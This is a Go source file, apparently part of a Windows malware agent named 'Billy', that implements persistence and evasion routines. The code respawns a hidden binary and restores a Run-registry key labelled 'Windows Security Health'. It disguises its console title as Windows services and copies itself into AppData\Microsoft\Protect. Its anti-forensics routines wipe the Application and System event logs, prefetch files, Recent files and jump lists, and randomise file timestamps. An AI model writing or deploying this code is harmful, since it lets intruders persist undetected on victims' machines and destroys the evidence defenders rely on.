//go:build windows
// +build windows

package guardprocesses

import (
	"Billy/agent/internal/logger"
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
	"unsafe"

	"github.com/shirou/gopsutil/v3/process"
	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

type windowsGuardProcesses struct{}

func newGuardProcesses() GuardProcesses {
	return &windowsGuardProcesses{}
}

func (g *windowsGuardProcesses) BackgroundTasks() {
	logger.Info("[*] Stage 7: Launching background tasks (Windows)")

	go g.goroutine1_Watchdog()
	go g.goroutine2_MutexCheck()
	go g.goroutine3_RegistryWatchdog()
	go g.goroutine4_ProcessCamouflage()
	go g.goroutine5_AntiForensics()

	logger.Info("[+] All background tasks running")
}

func (g *windowsGuardProcesses) goroutine1_Watchdog() {
	for {
		time.Sleep(30 * time.Second)

		if _, err := os.Stat(constants.HiddenPath_Windows); os.IsNotExist(err) {
			logger.Info("[!] Watchdog: Binary missing, restoring...")
			continue
		}

		if isProcessRunningWindows(constants.PersistenceName_Windows) {
			continue
		}

		logger.Info("[!] Watchdog: Process not running, respawning...")
		cmd := exec.Command(constants.HiddenPath_Windows)
		cmd.SysProcAttr = &windows.SysProcAttr{
			HideWindow:    true,
			CreationFlags: windows.CREATE_NO_WINDOW,
		}
		if err := cmd.Start(); err == nil {
			pidFile := filepath.Join(constants.PersistenceDir_Windows, ".pid")
			os.WriteFile(pidFile, []byte(fmt.Sprintf("%d", cmd.Process.Pid)), 0644)
		}
	}
}

func isProcessRunningWindows(name string) bool {
	processes, err := process.Processes()
	if err != nil {
		return false
	}

	target := strings.ToLower(name)
	for _, p := range processes {
		pName, err := p.Name()
		if err != nil {
			continue
		}
		if strings.EqualFold(pName, target) {
			return true
		}
	}
	return false
}

func restoreBinaryWindows() {
	logger.Info("+++++++++++++++++++++")
	selfExe, err := os.Executable()
	if err != nil {
		return
	}

	selfData, err := os.ReadFile(selfExe)
	if err != nil {
		return
	}

	os.MkdirAll(constants.PersistenceDir_Windows, 0700)
	os.WriteFile(constants.HiddenPath_Windows, selfData, 0755)

	setHiddenAttribute(constants.HiddenPath_Windows)

	backupDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Protect")
	backupPath := filepath.Join(backupDir, constants.PersistenceName_Windows)
	os.MkdirAll(backupDir, 0700)
	os.WriteFile(backupPath, selfData, 0755)
}

func (g *windowsGuardProcesses) goroutine2_MutexCheck() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateMutex := kernel32.NewProc("CreateMutexW")

	mutexName, _ := windows.UTF16PtrFromString("Global\\WindowsSecurityHealth")
	handle, _, _ := procCreateMutex.Call(0, 0, uintptr(unsafe.Pointer(mutexName)))

	if handle == 0 {
		logger.Info("[!] Another instance detected, exiting")
		os.Exit(0)
	}

	for {
		time.Sleep(5 * time.Minute)
	}
}

func (g *windowsGuardProcesses) goroutine3_RegistryWatchdog() {
	for {
		time.Sleep(1 * time.Minute)

		keyPath := `Software\Microsoft\Windows\CurrentVersion\Run`
		valueName := "Windows Security Health"

		key, err := registry.OpenKey(
			registry.CURRENT_USER,
			keyPath,
			registry.QUERY_VALUE,
		)
		if err != nil {
			continue
		}

		value, _, err := key.GetStringValue(valueName)
		key.Close()

		if err != nil || !strings.Contains(value, constants.PersistenceName_Windows) {
			logger.Info("[!] Registry key missing, restoring...")
			key, _ := registry.OpenKey(
				registry.CURRENT_USER,
				keyPath,
				registry.SET_VALUE,
			)
			key.SetStringValue(valueName, constants.HiddenPath_Windows)
			key.Close()
		}
	}
}

func (g *windowsGuardProcesses) goroutine4_ProcessCamouflage() {
	for {
		time.Sleep(5 * time.Minute)
		disguiseProcessWindows()
	}
}

func disguiseProcessWindows() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetConsoleTitle := kernel32.NewProc("SetConsoleTitleW")

	fakeTitles := []string{
		"Windows Security Health Service",
		"Microsoft Windows Operating System",
		"Windows Update Service",
	}

	titleIndex := time.Now().Unix() % int64(len(fakeTitles))
	title, _ := windows.UTF16PtrFromString(fakeTitles[titleIndex])
	procSetConsoleTitle.Call(uintptr(unsafe.Pointer(title)))
}

func (g *windowsGuardProcesses) goroutine5_AntiForensics() {
	for {
		time.Sleep(15 * time.Minute)
		cleanEventLogs()
		cleanPrefetch()
		cleanRecentFiles()
		cleanTempFiles()
		randomizeTimestampsWindows()
	}
}

func cleanEventLogs() {
	logs := []string{"Application", "System"}

	for _, log := range logs {
		cmd := exec.Command("wevtutil", "cl", log)
		cmd.SysProcAttr = &windows.SysProcAttr{HideWindow: true}
		cmd.Run()
	}
}

func cleanPrefetch() {
	prefetchDir := filepath.Join(os.Getenv("WINDIR"), "Prefetch")
	exeName := strings.TrimSuffix(constants.PersistenceName_Windows, ".exe")

	matches, _ := filepath.Glob(filepath.Join(prefetchDir, exeName+"*.pf"))
	for _, match := range matches {
		os.Remove(match)
	}
}

func cleanRecentFiles() {
	recentDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent")
	os.RemoveAll(recentDir)
	os.MkdirAll(recentDir, 0700)

	jumpListsDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent", "AutomaticDestinations")
	os.RemoveAll(jumpListsDir)
}

func cleanTempFiles() {
	tmpDirs := []string{
		os.TempDir(),
		filepath.Join(os.Getenv("LOCALAPPDATA"), "Temp"),
		filepath.Join(os.Getenv("WINDIR"), "Temp"),
	}

	for _, dir := range tmpDirs {
		matches, _ := filepath.Glob(filepath.Join(dir, "*.exe"))
		for _, match := range matches {
			if strings.Contains(match, constants.PersistenceName_Windows) {
				os.Remove(match)
			}
		}
	}
}

func randomizeTimestampsWindows() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateFile := kernel32.NewProc("CreateFileW")
	procSetFileTime := kernel32.NewProc("SetFileTime")
	procCloseHandle := kernel32.NewProc("CloseHandle")
	procGetSystemTime := kernel32.NewProc("GetSystemTime")

	type systemtime struct {
		Year, Month, DayOfWeek, Day, Hour, Minute, Second, Milliseconds uint16
	}

	var st systemtime
	procGetSystemTime.Call(uintptr(unsafe.Pointer(&st)))

	randomHour := uint16(time.Now().Unix() % 24)
	randomMinute := uint16(time.Now().Unix() % 60)

	st.Hour = randomHour
	st.Minute = randomMinute

	paths := []string{
		constants.HiddenPath_Windows,
		filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "WindowsSecurity.lnk"),
	}

	for _, path := range paths {
		ptr, _ := windows.UTF16PtrFromString(path)
		handle, _, _ := procCreateFile.Call(
			uintptr(unsafe.Pointer(ptr)),
			uintptr(0x40000000),
			uintptr(0x1),
			0,
			uintptr(0x3),
			0,
			0,
		)
		if handle != 0 && handle != ^uintptr(0) {
			procSetFileTime.Call(handle, 0, 0, uintptr(unsafe.Pointer(&st)))
			procCloseHandle.Call(handle)
		}
	}
}

func setHiddenAttribute(path string) {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetFileAttributes := kernel32.NewProc("SetFileAttributesW")

	ptr, _ := windows.UTF16PtrFromString(path)
	procSetFileAttributes.Call(uintptr(unsafe.Pointer(ptr)), uintptr(0x2))
}
